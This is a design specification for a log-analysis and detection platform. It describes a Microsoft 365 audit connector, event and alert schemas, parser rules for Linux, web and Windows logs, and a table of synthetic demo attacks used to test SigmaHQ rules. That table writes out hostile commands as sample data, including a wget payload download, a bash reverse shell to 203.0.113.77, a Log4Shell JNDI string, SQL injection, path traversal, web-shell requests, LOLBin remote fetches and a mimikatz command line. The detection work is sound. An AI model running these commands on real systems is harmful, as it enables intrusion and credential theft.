- **Errors** (`describeFailure`): a run's error is one of `auth_failed`, `forbidden`, `throttled`, `unavailable`, `invalid_response`, `subscription`, `credentials_unreadable`, `missing_key`, `storage`, `log_closed` (nothing of its log is read for a while, §7.9, and the next run is when it is) or `internal`, with a message in Centinela's words plus codes checked by pattern (HTTP status, `AF20022`, `AADSTS7000215`, `ECONNRESET`, a SQLSTATE), never the source's own text, which can quote what was sent. An error of unknown origin says to read the server's log, where it is logged whole. Status: `waiting` before the first run, `ok`, `failing`, `throttled`, `disabled`, or `unavailable` without the key or with credentials the key cannot open.

The Microsoft 365 connector (`m365/`) reads the Office 365 Management Activity API with an application the organization registers (permission `ActivityFeed.Read`, a client secret):

1. A token from `https://login.microsoftonline.com/{tenant}/oauth2/v2.0/token` (client credentials, `scope=https://manage.office.com/.default`), kept until five minutes before it expires, between runs too, for the same credentials.
2. `GET subscriptions/list`, and `POST subscriptions/start?contentType=` for each content type the settings name that is not enabled (`Audit.AzureActiveDirectory` and `Audit.Exchange` by default; `Audit.SharePoint` and `Audit.General` on request). Centinela never stops a subscription.
3. Per content type: finish the blob in progress, then `GET subscriptions/content?contentType=&startTime=&endTime=` in windows of at most 24 hours from the position's `listedTo` minus one hour (a new connector: the last 24 hours; never further back than Microsoft's seven days), following the `NextPageUri` header, or `NextPageUrl`, as Microsoft's troubleshooting page names it (S17-R09); then `GET` each blob not stored yet, oldest `contentCreated` first, each content id and each address once however often the listing names it (S17-R06). Content is listed by the time on Microsoft's clock, so a listing ends at that clock's time, read from the `Date` header of the feed's last answer, and never after this machine's: with a clock that runs ahead, a listing that ended at this machine's time claimed content that did not exist yet, and nothing was read (S17-R02). A wrong `Date` can only hold reading back; without one, this machine's clock is used. The same clock says what Microsoft still keeps, and a difference of five minutes or more is logged.
4. The entries of a blob that can be records (objects with `CreationTime` and `Id` as text; the others are counted in the run's log line) are sorted by `CreationTime`, `Id` and, for two that share both, their text, and stored in chunks with the position: per content type `listedTo`, `done` (the blobs of the last hour already stored, at most 20,000) and `current` (the blob being stored, how many of its records are and, for a blob whose answer could not be read, since when); `lost` counts what could never be read. A record nested too deep to be written as a line, or too long for one, is fitted first: long strings and arrays cut, nesting below eight levels dropped (S17-R04).

Every request carries `PublisherIdentifier`, the tenant's own id, has a 60-second deadline and a size limit on its answer (8 MiB, 64 MiB for a blob); a listing follows at most 500 pages. Every answer is checked with zod. A redirect is never followed (S17-R01): followed, a `307` or `308` answer to the token request would post the client secret to the address it names, and any redirect would take the request, and the answer, to a host nobody checked; such an answer is `invalid_response`. A URL Microsoft hands back gets the token only when it is `https://manage.office.com/api/v1.0/<this tenant>/activity/feed/...` (or `/api/v1/`), without port, user or fragment. `401` and `403` are `forbidden` (a `401` drops the cached token), `429` is `throttled` with its `Retry-After`, and so is `AF429` under any status, since Microsoft's troubleshooting page shows it with `403` (S17-R08); `AF20022` and `AF20023` are `subscription`, other `5xx` and network failures `unavailable`. A blob that is gone (`AF20050`, `AF20051`), larger than 64 MiB, or that holds more than four million values is passed and counted in `lost`, since it would fail the same way every time. The values (arrays, objects and their members) are counted in one pass over the text before it is parsed: the byte limit bounds the text, not the heap, and 64 MiB of empty objects ended the process (S17-R03). A blob answered with `200` and something that is not a list of records (not JSON, or not a list) may be a proxy's page in its place: it stays the blob in progress, the run fails as `invalid_response`, the next runs ask again, and it is passed and counted only after an hour of such answers (S17-R07). A connector stopped for more than seven days counts the gap as lost and logs it.

## 3. Data model (`packages/shared`)

All types are inferred from zod schemas so the server validates and the web client parses with the same definitions.

### 3.1 NormalizedEvent

```ts
export type SourceType = 'linux_auth' | 'nginx_access' | 'apache_access' | 'sysmon' | 'windows_event'
  | 'syslog' | 'fortigate'           // S16
  | 'sysmon_linux' | 'journald'      // S15
  | 'm365_audit'                     // S17
  | 'mikrotik'                       // S66
  | 'caddy_access' | 'traefik_access'; // S68
export type EventCategory = 'authentication' | 'iam' | 'session' | 'process' | 'web' | 'network' | 'file'
  | 'configuration' | 'registry' | 'driver' | 'library' | 'other';  // ECS values; the last four came with S13
export type Outcome = 'success' | 'failure' | 'unknown';
export interface LogSource { product?: string; service?: string; category?: string }
export type FieldValue = string | number | boolean | null;

export interface NormalizedEvent {
  id: string;                 // UUIDv7 assigned by the pipeline
  ts: string;                 // event time, ISO 8601 in UTC
  ingestedAt: string;         // ISO 8601 in UTC
  source: SourceType;
  host: string;
  logsources: LogSource[];    // Sigma logsources this event belongs to; primary first (§5.2)
  category: EventCategory;
  action: string;             // see §4 tables, e.g. 'ssh_login', 'http_request', 'process_start'
  outcome: Outcome;
  user?: string;              // at most 512 characters, so its index can hold it (S16-R01)
  srcIp?: string;             // IPv4 or IPv6, normalized (no brackets, no zone)
  srcPort?: number;
  message: string;            // raw line as received, truncated to 8,192 characters
  fields: Record<string, FieldValue>;
}
```

`fields` is the view that rules match against. It always contains ECS-style keys and, per source, the Sigma field names that SigmaHQ rules use:

| Key family | Examples | Present for |
| --- | --- | --- |
| ECS-style (always) | `event.action`, `event.outcome`, `event.category`, `host.name`, `process.name`, `process.pid`, `user.name`, `source.ip`, `source.port` | every source (when known) |
| Linux specifics | `ssh.method`, `ssh.invalid_user`, `sudo.command`, `sudo.target_user`, `sudo.tty`, `sudo.pwd`, `group.name`, `user.target.name`, `session.service` | `linux_auth`; `syslog` from a `linux` sender; `journald` |
| Sigma webserver | `c-ip`, `cs-username`, `cs-host`, `cs-method`, `cs-uri-stem`, `cs-uri-query`, `cs-version`, `sc-status`, `sc-bytes`, `cs-referer`, `cs-user-agent` | `nginx_access`, `apache_access`, `caddy_access`, `traefik_access` |
| ECS web | `http.request.method`, `url.domain`, `url.path`, `url.query`, `url.original`, `url.decoded` when what was asked for says something else than what was written (S75), `http.response.status_code`, `http.response.body.bytes`, `http.request.referrer`, `user_agent.original`, `http.version`, and `http.request.headers` in a line of Caddy or of Traefik that is longer than `message` (§4.2) | web sources |
| Sigma Windows | `Image`, `CommandLine`, `OriginalFileName`, `ParentImage`, `ParentCommandLine`, `User`, `IntegrityLevel`, `Hashes`, `TargetObject`, `TargetFilename`, `QueryName`, `ScriptBlockText`, ...; the Security log's own (`TargetUserName`, `LogonType`, `IpAddress`, `SubjectUserName`, `NewProcessName`, `ServiceName`, `TaskName`, ...); `EventID`, `Provider_Name`, `Channel`, `Computer` from the envelope | `sysmon`, `windows_event` |
| ECS Windows | `event.code`, `event.provider`, `winlog.channel` (the envelope), `user.domain`, `user.id`, `user.target.*`, `group.*`, `process.*`, `dll.*`, `registry.path`, `dns.question.name`, `file.*`, `destination.*` | `sysmon`, `windows_event` |
| ECS syslog | `log.syslog.priority`, `log.syslog.facility.code`, `log.syslog.facility.name`, `log.syslog.severity.code`, `log.syslog.severity.name`, `log.syslog.version`, `log.syslog.hostname`, `log.syslog.appname`, `log.syslog.procid`, `log.syslog.msgid`, `log.syslog.structured_data` | `syslog`, `fortigate` |
| Collector | `syslog.product`, `syslog.transport` (`udp`, `tcp`, `tls`, `mtls`), `syslog.peer` (the sender's address) | `syslog`, `fortigate`, `mikrotik` received by the collector |
| FortiGate | every pair under FortiOS's name (`type`, `subtype`, `logid`, `action`, `cfgpath`, `srcip`, `dstport`, `user`, `msg`, ...); `observer.*`, `destination.ip`, `destination.port`, `network.transport` | `fortigate` |
| MikroTik (S66) | `mikrotik.topics`, `mikrotik.service`, `mikrotik.change`, `mikrotik.command` and the rest of §4.10; `client.address`, `observer.*`, and what goes through its firewall as in the row above | `mikrotik` |
| Sigma Linux (Sysmon for Linux) | the event data under Sysmon's names (`Image`, `CommandLine`, `CurrentDirectory`, `User`, `LogonId`, `ParentImage`, `ParentCommandLine`, `ParentUser`, `DestinationIp`, `DestinationPort`, `Initiated`, `TargetFilename`, ...); `EventID`, `Provider_Name`, `Channel`, `Computer` from the envelope; `event.code`, `event.provider`, and the ECS keys of Sysmon on Windows (`process.*`, `process.parent.*`, `destination.*`, `network.*`, `file.*`) | `sysmon_linux`; `journald` entries of Sysmon |
| journald | `journald.cursor`, `journald.pid`, `journald.uid`, `journald.gid`, `journald.process.name`, `journald.process.executable`, `journald.process.command_line` (what journald knows about the program that logged), `systemd.unit`, `systemd.transport`, `log.syslog.facility.*`, `log.syslog.severity.*` | `journald` |
| Microsoft 365 | the record's scalar properties under their own names (`Operation`, `Workload`, `ResultStatus`, `UserId`, `ApplicationId`, ...), the pairs of `ExtendedProperties` and `Parameters` (`RequestType`, `ForwardTo`), `ModifiedProperties.<Name>.NewValue` and `.OldValue`; `event.provider`, `event.code`, `organization.id`, `user.target.name`, `m365.role`, `m365.forward_to`, `m365.forward_external` (§4.7) | `m365_audit` |

SigmaHQ rules use Sigma field names or keyword lists (matched against `message`). Centinela's own rules use the ECS-style keys.

### 3.2 Alert

```ts
export type Level = 'informational' | 'low' | 'medium' | 'high' | 'critical';
export type AlertStatus = 'new' | 'acknowledged' | 'closed';
export type Resolution = 'true_positive' | 'false_positive' | 'benign';

export interface Alert {
  id: string;                     // UUIDv7
  ruleId: string;
  ruleTitle: string;
  ruleType: 'sigma' | 'correlation' | 'system';   // system: raised by a monitor (§7.1), not a rule
  level: Level;
  status: AlertStatus;
  resolution: Resolution | null;
  note: string | null;
  dedupKey: string;
  groupKey: string | null;        // e.g. 'source.ip=203.0.113.45'
  host: string | null;
  techniques: string[];           // e.g. ['T1110.001']
  tactics: string[];              // ATT&CK shortnames derived from techniques, e.g. ['credential-access']
  // 100 of each at most; `more` has the kinds of which its events name others (§7)
  entities: { ips: string[]; users: string[]; hosts: string[]; more?: ('ips' | 'users' | 'hosts')[] };
  firstSeen: string;              // by what its events say
  lastSeen: string;
  matchedAt: string;              // its last match, by the clock of the server (§7)
  count: number;                  // matches folded into this alert
  author: string | null;          // DRL 1.1 attribution for SigmaHQ rules
  ruleUrl: string | null;
  license: 'DRL-1.1' | 'MIT' | 'AGPL-3.0-only' | null;
  createdAt: string;
  updatedAt: string;
}
```

### 3.3 RuleMeta

```ts
export interface RuleMeta {
  id: string;                     // Sigma id (UUID)
  name: string | null;            // Sigma `name`, used by correlation references
  title: string;
  description: string | null;
  type: 'sigma' | 'correlation';
  level: Level;                   // of its alerts
  authorLevel?: Level;            // what its author gave it, when another was chosen here (S26, §5.9)
  status: string | null;          // stable | test | experimental
  author: string | null;
  references: string[];
  date: string | null;
  modified: string | null;
  tags: string[];
  techniques: string[];           // from tags 'attack.tNNNN[.NNN]', upper-cased
  tactics: string[];              // derived from techniques via data/mitre-attack
  logsource: LogSource | null;
  falsepositives: string[];
  origin: 'sigmahq' | 'centinela' | 'own'; // own: written in the dashboard (S30, §5.12)
  path: string;                   // repo-relative; an own rule has no file, and this is made of its id
  url: string | null;             // https://github.com/SigmaHQ/sigma/blob/<commit>/rules/<path below rules/sigma>,
                                  // or rules-emerging-threats/ for what is in emerging-threats/ (S31);
                                  // of an own rule that is a copy, the link of the rule it comes from
  license: 'DRL-1.1' | 'MIT' | null; // null: an own rule that is not a copy of one of SigmaHQ
  supported: boolean;
  unsupportedReason: string | null;
  buildingBlock: boolean;         // referenced by a correlation with generate: false
  enabled: boolean;
}
```

The SigmaHQ commit is the one recorded in `rules/sigma/README.md`.

## 4. Log sources and parsers

Each parser says what it reads (`Parser.input`, S11): `line` for `linux_auth`, `nginx_access`, `apache_access`, `caddy_access`, `traefik_access` and `sysmon_linux`, a log line; `object` for `sysmon`, `windows_event`, `journald` and every later source whose events are JSON objects, the JSON text of one event. It decides what an NDJSON line becomes (§9). `syslog`, `fortigate` and `mikrotik` are `object` too, so the collector's envelope reaches them whole; a line of plain text still reaches them as text (§4.5). So is `m365_audit` (S17), one audit record of Microsoft 365 per line (§4.9).

Rule routing uses `logsources` (§5.2). Each parser sets them as follows:

| Source | `logsources` (primary first) |
| --- | --- |
| `linux_auth`, program `sshd` | `{product: linux, service: sshd}`, `{product: linux, service: auth}` |
| `linux_auth`, program `sudo` | `{product: linux, service: sudo}`, `{product: linux, service: auth}` |
| `linux_auth`, any other program | `{product: linux, service: auth}` |
| `nginx_access` | `{category: webserver}`, `{service: nginx}` |
| `apache_access` | `{category: webserver}`, `{service: apache}` |
| `caddy_access` | `{category: webserver}`, `{service: caddy}` |
| `traefik_access` | `{category: webserver}`, `{service: traefik}` |
| `windows_event`, Sysmon | the event ID's categories in the Sigma taxonomy (§4.4), and `dns` for event 22 (S25), then `{product: windows, service: sysmon}` |
| `windows_event`, Security | `{product: windows, service: security}`; event 4688 first `{product: windows, category: process_creation}` |
| `windows_event`, PowerShell | event 4104 first `{product: windows, category: ps_script}`; then `{product: windows, service: powershell}` |
| `windows_event`, OpenSSH (S83) | `{product: windows, service: openssh}` for its operational log, then, when the server wrote it, `{product: linux, service: sshd}`: it is the program of Linux and says the same |
| `windows_event`, any other channel | `{product: windows, service: <the channel's Sigma service>}`, or `{product: windows}` for a channel the taxonomy does not name or an event that names neither provider nor channel; what Microsoft Defender says about a threat first `{product: windows, category: antivirus}` (S25) |
| `sysmon` | as `windows_event` for Sysmon; an event from another provider `{product: windows}`; an event that names neither provider nor channel is taken for Sysmon |
| `syslog` | `{product: <configured for the sender>, service: <program>}`; for `linux`, then `{product: linux, service: auth}` for the `auth` and `authpriv` facilities and `{product: linux, service: syslog}` for the others (§4.5); without a product, `{service: <program>}` |
| `fortigate` | `{product: fortigate, service: <type>}` for `traffic`, `event` and `utm`; `{product: fortigate}` for anything else; then `{product: fortigate, category: <c>}` for the web filter, DNS, the antivirus and the traffic (S25, §4.6) |
| `mikrotik` | `{product: mikrotik, service: <its first topic>}`, or `{product: mikrotik}` when it does not say its topics (§4.10) |
| `sysmon_linux` | `{product: linux, category: <c>}` for each Sigma category of the event ID (§4.4, §4.7), then `{product: linux, service: sysmon}` |
| `journald` | Sysmon's entries as `sysmon_linux`; any other entry `{product: linux, service: <program>}`, then `{product: linux, service: auth}` for the `auth` and `authpriv` facilities and `{product: linux, service: syslog}` for the others, as a `linux` syslog sender (§4.5, §4.8) |
| `m365_audit` | `{product: m365, service: audit}` for every record type (§4.9) |

### 4.1 Linux auth.log

Line formats: RFC 3164 `Oct 25 14:03:12 bastion-01 sshd[1234]: <message>` (no year, no zone: use `IngestContext.defaultYear` and `timezone`; if the result is more than 24 h after `receivedAt`, subtract one year) and RFC 3339 `2026-10-25T14:03:12.123456-05:00 bastion-01 sshd[1234]: <message>` (Ubuntu 23.10+ default). The `[pid]` part is optional. `host.name` comes from the line.

| Program | Message pattern (regex-like) | action | outcome | category | Extra fields |
| --- | --- | --- | --- | --- | --- |
| sshd | `Accepted (password\|publickey\|keyboard-interactive/pam\|gssapi-with-mic) for U from IP port P` | `ssh_login` | success | authentication | `ssh.method` |
| sshd | `Failed (password\|publickey\|none\|keyboard-interactive/pam) for (invalid user )?U from IP port P` | `ssh_login` | failure | authentication | `ssh.method`, `ssh.invalid_user` |
| sshd | `Failed publickey for (invalid user )?U from IP port P ssh2: TYPE FINGERPRINT`, which sshd writes with `LogLevel VERBOSE` for each key that a client offers and it refuses. The end of the line is sshd's, so the address is the last one. With a certificate, whose `ID` is a text that the client chose, the line is read from its beginning, and only for an account that exists. No rule counts these: a client offers every key that it has each time that somebody signs in (S89) | `ssh_login` | failure | authentication | `ssh.method` (`publickey`), `ssh.invalid_user` |
| sshd | `error: PAM: Authentication failure for U from IP`, which is all that sshd writes of the first three failures of a connection by keyboard-interactive for an account that exists: its `Failed` comes from the fourth on, and both count. For an account that is not there the line says `illegal user`, the `Failed` one always comes, and that is the failure (unseen review, R09) | `ssh_login` | failure | authentication | `ssh.method` (`keyboard-interactive/pam`), `ssh.invalid_user` (false) |
| sshd | `Invalid user U from IP( port P)?` | `ssh_invalid_user` | failure | authentication | `ssh.invalid_user=true` |
| sshd | `error: maximum authentication attempts exceeded for (invalid user )?U from IP port P ssh2 \[preauth\]` | `ssh_max_auth_exceeded` | failure | authentication | |
| sshd | `Connection (closed\|reset) by (authenticating\|invalid) user U IP port P \[preauth\]`, `Connection (closed\|reset) by IP port P( \[preauth\])?` | `ssh_preauth_close` | unknown | session | |
| sshd | `Received disconnect from IP port P:.*`, `Disconnected from (user U )?IP port P` | `ssh_disconnect` | unknown | session | |
| sshd | `Disconnecting ((authenticating\|invalid) user U )?IP port P: R` | `ssh_disconnect` | failure | session | `ssh.reason=R` |
| sshd | `Unable to negotiate with IP port P: R`, `banner exchange: Connection from IP port P: R` | `ssh_negotiation_failure` | failure | session | `ssh.reason=R` |
| sshd | `pam_unix\(sshd:auth\): authentication failure; .* rhost=IP( +user=U)?` | `ssh_pam_auth_failure` | failure | authentication | |
| any | `pam_unix\((S):session\): session opened for user U(\(uid=N\))? by .*` | `session_opened` | success | session | `session.service=S` |
| any | `pam_unix\((S):session\): session closed for user U` | `session_closed` | success | session | `session.service=S` |
| sudo | `U : KEYS` | `sudo_command` | success | process | `sudo.*` |
| sudo | `U : N incorrect password attempts? ; KEYS` | `sudo_auth_failure` | failure | authentication | `sudo.*` |
| sudo | `pam_unix\(sudo:auth\): authentication failure; .* user=U`, `... auth could not identify password for \[U\]` | `sudo_auth_failure` | failure | authentication | |
| sudo | `U : user NOT in sudoers ; KEYS` | `sudo_not_in_sudoers` | failure | iam | `sudo.*` |
| sudo | `U : <any other reason> ; KEYS` | `sudo_command_denied` | failure | iam | `sudo.*`, `sudo.reason` |
| sudo | `U : \(command continued\) C` | `sudo_command_continued` | unknown | process | `sudo.command` |
| useradd | `new user: name=U, UID=N, GID=N, home=H, shell=S(, from=.*)?` | `user_created` | success | iam | `user.id`, `group.id` |
| useradd, groupadd | `new group: name=G, GID=N` | `group_created` | success | iam | `group.name` |
| useradd, usermod, gpasswd | `add 'U' to (shadow )?group 'G'`, `user U added by \S+ to group G` | `user_added_to_group` | success | iam | `group.name` |
| gpasswd | `members of group G set by \S+ to LIST` | `group_members_set` | success | iam | `group.name`, `group.members=LIST` |
| userdel, usermod, gpasswd | `delete 'U' from (shadow )?group 'G'`, `user U removed by \S+ from group G` | `user_removed_from_group` | success | iam | `group.name` |
| userdel | `delete user 'U'` | `user_deleted` | success | iam | |
| userdel, groupdel | `removed (shadow )?group 'G' owned by '...'`, `group 'G' removed` | `group_deleted` | success | iam | `group.name` |
| groupmod, gpasswd | `group changed in /etc/group \(group G/N, C\)`, `(administrators\|password) of group G (set\|changed\|removed) by \S+( to \S*)?` | `group_changed` | success | iam | `group.name`, `group.changes=C` |
| usermod, chsh, chfn, chage | `(change\|lock\|unlock) user 'U' C`, `change user name 'U' to '...'`, `changed user 'U' C`, `changed password expiry for U` | `user_changed` | success | iam | `user.changes=C` |
| passwd, chpasswd, usermod | `pam_unix\((ch)?passwd:chauthtok\): password changed for U`, `password for 'U' changed by '...'`, `change user 'U' password` | `password_changed` | success | iam | |
| su | `\(to R\) U on \S+`, `Successful su for R by U` | `su_session` | success | authentication | `user.target.name=R` |
| su | `FAILED SU \(to R\) U on \S+`, `pam_authenticate: Authentication failure` | `su_failure` | failure | authentication | `user.target.name=R` |
| systemd-logind | `New session \S+ of user U\.` / `Removed session \S+\.` | `logind_session_new` / `logind_session_removed` | success | session | |
| any | anything else | `other` | unknown | other | |

`user` is the account the event is about (for sudo, the invoking user; the target goes to `sudo.target_user`).

`KEYS` are `NAME=value` parts with ` ; ` between them: `HOST`, `TTY`, `PWD`, `USER`, `GROUP`, `ENV` and, always the last, `COMMAND`, which takes the rest of the line. `TTY` is there only when the command came from a terminal, so a web shell, a cron job or a script leaves none, and a refusal such as `unknown user X` has no `COMMAND` (S15b-02). The patterns are what Ubuntu 24.04 writes, recorded (`packages/server/test/parsers/recorded/`).

A line is read to its end whatever is in it. sshd escapes what a client says, but sudo writes a command and its directory as they came, and useradd, usermod and gpasswd a name (`useradd --badname`), so whoever runs them chooses the characters. In a regular expression of JavaScript `.` does not match a carriage return, U+2028 nor U+2029 unless it has the `s` flag, and `\S` takes the last two and the other spaces of Unicode for a space. Every expression of `linux-auth.ts` and `linux-auth-messages.ts` has that flag and reads a word up to the next space of ASCII, which is what those programs put between two. Without that, U+2028 in a command left its line of auth.log refused, and `other` through the journal and the collector, which read a message with the same expressions (unseen review, R10).

### 4.2 Web access logs (nginx, Apache, Caddy and Traefik)

Every format gives the same event (`packages/server/src/parsers/web/`), so a rule for `category: webserver` finds the same thing whichever server wrote it.

| Source | Formats |
| --- | --- |
| `nginx_access` | `combined`: `$remote_addr - $remote_user [$time_local] "$request" $status $body_bytes_sent "$http_referer" "$http_user_agent"`, optionally followed by a request time. The two of Nginx Proxy Manager, which begin with the time and say which site was asked for, but neither the user nor the version of HTTP (S68) |
| `apache_access` | `combined`; `common`, without the referer and the user agent, which is what Red Hat and its family write for HTTPS; `vhost_combined`, with the site and its port first, which Debian and Ubuntu write in `other_vhosts_access.log` (S68) |
| `caddy_access` | the JSON of its access logger (`http.log.access`). Any other line of Caddy is refused, also the one of an error, whose request is in the access log too (S68) |
| `traefik_access` | JSON, which is the one to ask for, and its text (S68) |

The time of the text formats is `25/Oct/2026:14:03:12 -0500`.

- `action`: `http_request`, or `http_malformed` when the request line is not `METHOD SP target SP HTTP/x` (scanners send TLS handshakes and garbage to HTTP ports; keep them). A request line is read as the servers read it: nginx takes more than one space between its parts, and both nginx and Apache answer one without a version whose target is a path, which is of HTTP/0.9 and has no `cs-version` (unseen review, R04). The method is any token of RFC 9110, of any length: nginx takes capitals, `_` and `-`, Apache every token, and each passes it on to an application that may answer whatever the method says, as PHP does (unseen review, R06).
- `outcome`: `success` for status < 400, `failure` for ≥ 400.
- Sigma fields keep the raw, URL-encoded text. A rule does not look only at that: §5.10 has what it sees (S75). `cs-uri-query` excludes the leading `?`. `-` means absent (omit the field). A client may ask for an address with its site in it (`GET http://shop.example/admin HTTP/1.1`), and nginx, Apache and Caddy answer it as they answer `/admin`: `cs-uri-stem` and `url.path` are the path without the site, as they are for a FortiGate (§5.10), and `url.original` is what was written (unseen review, R05).
- `url.query_decoded` holds a best-effort decoded copy for display only; rules do not use it. A null character in it is U+FFFD, since PostgreSQL stores none. `url.decoded` is the whole address without its escapes, however many times it was escaped, when that is another text and has 8,192 characters at most. It is there to be found: whoever looks for `union select`, or runs a rule over what is stored, goes by the words of an event (S75).
- `$remote_user` is whatever the client wrote in its `Authorization: Basic` header, with its spaces and brackets: it is all that there is between the identity and the time, and the time is the first text between brackets that has the quote of the request right after it.
- A line longer than `MAX_LINE_LENGTH` is read up to the cut and marked `log.flags: truncated`, as an event of Sysmon for Linux is (§4.7): the fields that arrived whole and what there is of the text that the cut fell in. A request without a status has `outcome: unknown`. So is a line of Caddy or of Traefik longer than a megabyte, or that a shipper cut: its JSON is closed where the cut fell (`json-line.ts`), and what Caddy writes before the headers is there.
- `cs-host` is the site that was asked for, as it was written, and `url.domain` its name without the port, for the formats that say it. For the others, `log.file.path` is the file that the line comes from, when who sends it says it (§9) and it is not the one that nginx or Apache has as it comes: each site usually has its own.
- Caddy writes every header of a request, and Traefik the ones that it is told to keep. Only the user agent and the referer are fields, and `message` keeps the first 8,192 characters of the line, so in a longer line the headers are `http.request.headers` too: `Name: value` as the client sent them, one in each line. Without it, what a rule looks for anywhere in the line (§5.3) was not looked for in a header after those characters, and nothing said so: behind an address of 8,200 letters, Log4Shell in a header of its own raised nothing. Headers of more than a field keeps are cut there, and the event says `log.flags: truncated`, which `centinela-web-request-cut` looks for (unseen review, R07).
- Who asked, behind another proxy: with Caddy, its `client_ip`, which is who it decides (`trusted_proxies`). With Traefik, the last address of `ClientHost`, which is the `X-Forwarded-For` of whoever it trusts: the ones before it are what somebody said. Who connected is in `caddy.peer` and `traefik.peer` when it is somebody else.
- The user of Caddy is somebody that it let in, so the inventory knows them (§8.11). The one of the others is what a client said.
- Traefik does not escape a backslash in its text, nor a quote in a query, and over HTTP/2 a query has spaces too. So its text is read from the end, where only Traefik writes: what goes last, the user agent, the referer, the size and the status. The request is all that is between the time and that status, so whoever writes those does not make a line that is refused, nor a request that was answered look like one that was not found. A line that begins like JSON and is not is read as text. What is before the time is the client's: the user, and the address too when Traefik trusts whoever brought the request. With ` - ` more than once there, which address Traefik saw is not in the line, and the event has none (unseen review, R03). Its text is never proof of who asked: its JSON is.

### 4.3 Demo data scenarios (`packages/loggen`)

Company: "Andes Retail". Hosts: `bastion-01` (SSH jump host), `web-01`, `web-02` (nginx), `db-01`, the inventory application server `app-01` (S15: a Java service with Sysmon for Linux, which ships its journal as `journalctl -o json --all` writes it, `samples/app-01/journal.jsonl`, source `journald`), and the Windows workstations `ws-0142` and `ws-0187` with Sysmon (S5, `samples/<host>/sysmon.jsonl`) and their Security log (S13, `samples/<host>/security.jsonl`, source `windows_event`: nested on `ws-0142`, Winlogbeat's documents on `ws-0187`). IP plan: attackers from documentation ranges `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`; customers from the benchmarking range `198.18.0.0/15`; office and servers in `10.20.0.0/16`. No real people, domains or public addresses.

| Id | Host | What happens | ATT&CK | Expected detections |
| --- | --- | --- | --- | --- |
| `ssh-bruteforce` | bastion-01 | 300 failed passwords for `root`/`admin` from 203.0.113.45 within 4 minutes | T1110.001 | correlation `centinela-ssh-bruteforce` |
| `password-spray` | bastion-01 | one failed attempt for each of 25 usernames from 198.51.100.23, one every ~48 seconds (20 minutes), so the brute-force threshold is never reached | T1110.003 | correlation `centinela-ssh-password-spraying` |
| `bruteforce-success` | bastion-01 | 40 failures within 3 minutes, then `Accepted password for deploy` from 203.0.113.77 | T1110.001, T1078 | correlations `centinela-ssh-bruteforce` and `centinela-ssh-bruteforce-success` |
| `post-compromise` | bastion-01 | `deploy` runs two commands through sudo, so auth.log records them as `COMMAND=` lines: `/usr/bin/sh -c cd /tmp; wget http://203.0.113.77/x; chmod +x x` and `/usr/bin/bash -c bash -i >& /dev/tcp/203.0.113.77/4444 0>&1` | T1105, T1059.004 | SigmaHQ `lnx_shell_susp_commands.yml`, `lnx_shell_susp_rev_shells.yml` |
| `privileged-user` | bastion-01 | `useradd` creates `backup2` with `GID=27` (the line must contain `GID=27,`), then `usermod -aG sudo backup2` | T1136.001, T1098 | SigmaHQ `lnx_privileged_user_creation.yml`; correlation `centinela-privileged-account-created` |
| `sudo-not-allowed` | db-01 | `intern` (not in sudoers) tries sudo three times | T1548.003 | base rule `centinela-sudo-user-not-in-sudoers` |
| `web-recon` | web-01 | about 600 requests in 3 minutes from 192.0.2.10 with Nikto (`Nikto/2.5.0`) and gobuster (`gobuster/3.6`) user agents, mostly 404 | T1595.002 | SigmaHQ `web_susp_useragents.yml`; correlation `centinela-web-scanning-burst` |
| `sqli` | web-01 | GET requests from 192.0.2.10 with user agent `sqlmap/1.8` whose query strings contain `UNION%20ALL%20SELECT` and `%271%27%3D%271`, answered 200 or 500 (the rule ignores 404) | T1190 | SigmaHQ `web_sql_injection_in_access_logs.yml` and `web_susp_useragents.yml` |
| `path-traversal` | web-02 | `GET /download?file=../../../../etc/passwd` and `GET /download?file=..%252f..%252f..%252fetc%252fpasswd`; in the query string, where the rule reads it too (§5.10) | T1190 | SigmaHQ `web_path_traversal_exploitation_attempt.yml` |
| `log4shell-probe` | web-02 | user agent `${jndi:ldap://203.0.113.99:1389/Basic/Command/Base64/aWQ=}`; the rule matches JNDI-Exploit-Kit paths such as `/Basic/Command/Base64/`. Keep it out of the query string, where `=${` would also fire `web_ssti_in_access_logs.yml` | T1190 | SigmaHQ `web_jndi_exploit.yml` |
| `webshell` | web-01 | `GET /uploads/img.php?cmd=whoami`, then `GET /uploads/img.php?cmd=net+user` | T1505.003 | SigmaHQ `web_win_webshells_in_access_logs.yml` |
| `office-macro-powershell` | ws-0142 | Word opens a macro document from Downloads and starts `powershell.exe` | T1566.001, T1204.002, T1059.001 | SigmaHQ `proc_creation_win_office_susp_child_processes.yml` |
| `encoded-powershell` | ws-0142 | that PowerShell starts `powershell.exe -EncodedCommand <base64 of a Write-Output line>` | T1059.001, T1027 | SigmaHQ `proc_creation_win_powershell_encode.yml` |
| `certutil-download` | ws-0142 | `certutil.exe -urlcache -split -f http://203.0.113.50/inventario.txt ...`, its connection (event 3) and the file it writes (event 11) | T1105 | SigmaHQ `proc_creation_win_certutil_download.yml`, `proc_creation_win_certutil_download_direct_ip.yml`; `centinela-win-lolbin-network-connection`, `centinela-win-lolbin-file-drop` |
| `scheduled-task` | ws-0142 | `schtasks.exe /Create ... /TR "notepad.exe C:\Users\Public\Downloads\inventario.txt"` | T1053.005 | SigmaHQ `proc_creation_win_schtasks_creation.yml`, `proc_creation_win_schtasks_env_folder.yml` |
| `mshta-remote-hta` | ws-0187 | `mshta.exe http://203.0.113.60/aviso-pago.hta` and its connection | T1218.005 | SigmaHQ `proc_creation_win_mshta_http.yml`; `centinela-win-lolbin-network-connection` |
| `regsvr32-scriptlet` | ws-0187 | `regsvr32.exe /s /n /u /i:http://203.0.113.60/demo.sct scrobj.dll` | T1218.010 | SigmaHQ `proc_creation_win_regsvr32_network_pattern.yml` |
| `rundll32-proxy` | ws-0187 | `rundll32.exe C:\Users\Public\Downloads\aviso.dat,DllRegisterServer` | T1218.011 | SigmaHQ `proc_creation_win_rundll32_uncommon_dll_extension.yml` |
| `credential-dumping` | ws-0187 | an elevated `cmd.exe` runs `mk.exe "privilege::debug" "sekurlsa::logonpasswords" exit` | T1003.001 | SigmaHQ `proc_creation_win_hktl_mimikatz_command_line.yml` |
| `windows-bruteforce` | ws-0187 | Remote Desktop exposed by mistake: 60 network sign-ins (4625, type 3) fail for `administrador`, `admin` and `soporte` from 198.51.100.77 in about 3 minutes | T1110.001 | correlation `centinela-win-bruteforce` |
| `windows-bruteforce-success` | ws-0142 | 24 failures for the local support account `soporte` from 203.0.113.88, then the right password (4624, type 3) | T1110.001, T1078 | correlations `centinela-win-bruteforce` and `centinela-win-bruteforce-success` |
